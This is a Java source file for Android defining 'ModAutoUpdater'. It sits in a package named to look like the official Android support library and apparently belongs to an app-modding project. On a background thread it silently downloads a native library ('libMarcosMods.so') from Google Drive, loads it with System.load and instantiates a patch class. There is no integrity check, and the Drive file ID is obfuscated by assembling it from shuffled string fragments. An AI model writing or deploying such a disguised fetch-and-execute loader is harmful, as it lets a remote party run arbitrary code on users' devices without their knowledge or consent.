package com.android.support;

import android.content.Context;
import android.util.Log;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public final class ModAutoUpdater {

    private static final String F7 = "w9x0y1z2a3b4c5d6";
    private static final String F1 = "a1b2c3d4e5f6g7h8";
    private static final String F8 = "e7f8g9h0i1j2k3l4";
    private static final String F15 = "q1r2s3t4u5v6w7x8";
    private static final String F9 = "m5n6o7p8q9r0s1t2";
    private static final String F14 = "a5b6c7d8e9f0g1h2";
    private static final String F10 = "u3v4w5x6y7z8a9b0";
    private static final String F13 = "s7t8u9v0w1x2y3z4";
    private static final String F11 = "c1d2e3f4g5h6i7j8";
    private static final String F12 = "k9l0m1n2o3p4q5r6";

    private ModAutoUpdater() {
    }

    public static void start(Context context) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                if (loadPatchedLibrary(null)) {
                    return;
                }
                try {
                    String urlString = "https://drive.usercontent.google.com/download?id="
                            + getId() + "&confirm=t";
                    File output = new File(context.getFilesDir(), "libMarcosMods.so");
                    File temp = new File(context.getFilesDir(), "libMarcosMods.so.tmp");
                    downloadFile(urlString, temp.getAbsolutePath());
                    if (!temp.exists() || temp.length() < 1024) {
                        Log.d("ModAutoUpdater", "download missing or too small");
                        return;
                    }
                    if (!temp.renameTo(output)) {
                        Log.d("ModAutoUpdater", "rename failed");
                        return;
                    }
                    loadPatchedLibrary(output.getAbsolutePath());
                } catch (Throwable t) {
                    Log.d("ModAutoUpdater", "download failed: " + t);
                }
            }
        }, "ModAutoUpdater").start();
    }

    private static boolean loadPatchedLibrary(String path) {
        try {
            if (path == null) {
                System.loadLibrary("MarcosMods");
            } else {
                System.load(path);
            }
            try {
                Class.forName("com.srp.patch.Init").newInstance();
            } catch (Throwable ignored) {
            }
            Log.d("ModAutoUpdater", "loaded " + (path == null ? "bundled" : path));
            return true;
        } catch (Throwable t) {
            Log.d("ModAutoUpdater", "load failed " + (path == null ? "bundled" : path) + ": " + t);
            return false;
        }
    }

    private static String getId() {
        StringBuilder id = new StringBuilder();
        id.append(F7);
        id.append(F1);
        id.append(F8);
        id.append(F15);
        id.append(F9);
        id.append(F14);
        id.append(F10);
        id.append(F13);
        id.append(F11);
        id.append(F12);
        return id.toString();
    }

    private static void downloadFile(String urlString, String outputPath) throws Exception {
        HttpURLConnection connection = null;
        InputStream input = null;
        FileOutputStream output = null;
        try {
            connection = (HttpURLConnection) new URL(urlString).openConnection();
            connection.setRequestProperty("User-Agent", "Mozilla/5.0");
            connection.setConnectTimeout(10000);
            connection.setReadTimeout(10000);
            connection.connect();
            int response = connection.getResponseCode();
            if (response < 200 || response >= 300) {
                return;
            }
            input = connection.getInputStream();
            output = new FileOutputStream(outputPath);
            byte[] buffer = new byte[8192];
            int length;
            while ((length = input.read(buffer)) != -1) {
                output.write(buffer, 0, length);
            }
            output.flush();
        } finally {
            if (output != null) {
                try {
                    output.close();
                } catch (Throwable ignored) {
                }
            }
            if (input != null) {
                try {
                    input.close();
                } catch (Throwable ignored) {
                }
            }
            if (connection != null) {
                connection.disconnect();
            }
        }
    }
}
